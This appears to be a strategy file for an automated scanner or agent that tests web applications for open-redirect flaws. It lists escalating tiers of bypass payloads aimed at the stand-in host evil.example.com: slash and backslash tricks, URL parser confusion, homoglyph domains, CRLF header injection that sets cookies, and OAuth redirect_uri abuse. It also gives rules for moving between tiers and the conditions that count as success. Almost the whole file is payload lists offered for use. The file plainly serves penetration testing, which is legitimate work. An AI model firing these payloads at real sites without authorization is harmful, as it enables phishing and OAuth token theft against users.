---
type: open_redirect
max_iterations: 4
---

# Open Redirect Refinement Strategy

## Tier 1: Canonical Absolute / Protocol-relative

```
https://evil.example.com/
http://evil.example.com/
//evil.example.com/
```

**成功条件**: oracle signal-a (location_header_redirects_to_external) AND signal-b。
**次 tier トリガー**: status 200 / 400, OR Location が `/dashboard` 等の内部パスに置換。

## Tier 2: Slash / Backslash / Whitespace Tricks

```
/\evil.example.com
\\evil.example.com
//\evil.example.com
/\\evil.example.com
///evil.example.com
////evil.example.com
/%5cevil.example.com
/%2fevil.example.com
%09//evil.example.com
%0a//evil.example.com
%0d//evil.example.com
%20//evil.example.com
```

**成功条件**: いずれかで Location が evil.example.com になる。
**次 tier トリガー**: 全 variants で internal path に強制置換。

## Tier 3: URL Parser Confusion

```
# userinfo: ブラウザは @ 以降をホストと解釈
https://target.com@evil.example.com/
https://target.com:password@evil.example.com/

# Scheme tricks
https:evil.example.com
https:/evil.example.com
https:\\evil.example.com
javascript://evil.example.com/%0aalert(1)   (XSS が成立すれば別 oracle)

# Path parameter abuse (RFC ambiguity)
https://target.com/login?next=%2F%2Fevil.example.com
https://target.com/login?next=//evil.example.com&checked=1

# IDN / homoglyph
https://tаrget.com/  (Cyrillic 'а')
https://xn--trget-1ja.com/  (Punycode)

# Trailing dot
https://evil.example.com./
```

**成功条件**: parser が target、ブラウザが evil と解釈する variant で confirmed。
**次 tier トリガー**: 全 variants で reject。

## Tier 4: CRLF / Header Injection / Chained

```
# CRLF injection (別 oracle 寄りだが open redirect として悪用)
?next=foo%0d%0aLocation:%20https://evil.example.com/
?next=foo%0d%0aSet-Cookie:%20session=x

# Open redirect chain via 自前 endpoint
1) /search?q=https://evil.example.com  (200 でも reflection あり)
2) /share?url=https://target.com/redirect?next=https://evil.example.com

# OAuth flow exploitation
/oauth/authorize?redirect_uri=https://evil.example.com&...
/oauth/authorize?redirect_uri=https://target.com.evil.example.com&...
/oauth/authorize?redirect_uri=https://target.com//evil.example.com

# POST-based redirect
POST /login next=https://evil.example.com  (form parameter)

# JSON / API redirects
{"redirect_url":"https://evil.example.com"}
```

**成功条件**: CRLF or OAuth で攻撃者ホストへ。
**尽きたら**: refuted_with_all_tiers (内部パス強制 + scheme allowlist 完備)。

## Tier Priority Rules

- **absolute_url_blocked (r1)** → Tier 2 (slash tricks)
- **validation_error_returned (r2)** → Tier 3 (parser confusion)
- **allowlist_enforced (r3)** → Tier 4 (OAuth + chain)
- **partial_bypass_needed (i1)** → Tier 2
- **userinfo_abuse (i2)** → Tier 3
- **crlf_injection_candidate (i3)** → Tier 4 (CRLF)

## メモ

- `curl -i` で Location ヘッダを必ず取得。ブラウザは redirect 先のリソースを取得してしまうため `--max-redirs 0` 推奨
- urlparse で host を抽出して exact match で判定 (substring 判定は誤検知)
- OAuth 文脈の open redirect は token leak に直結 → severity 上げ (high)
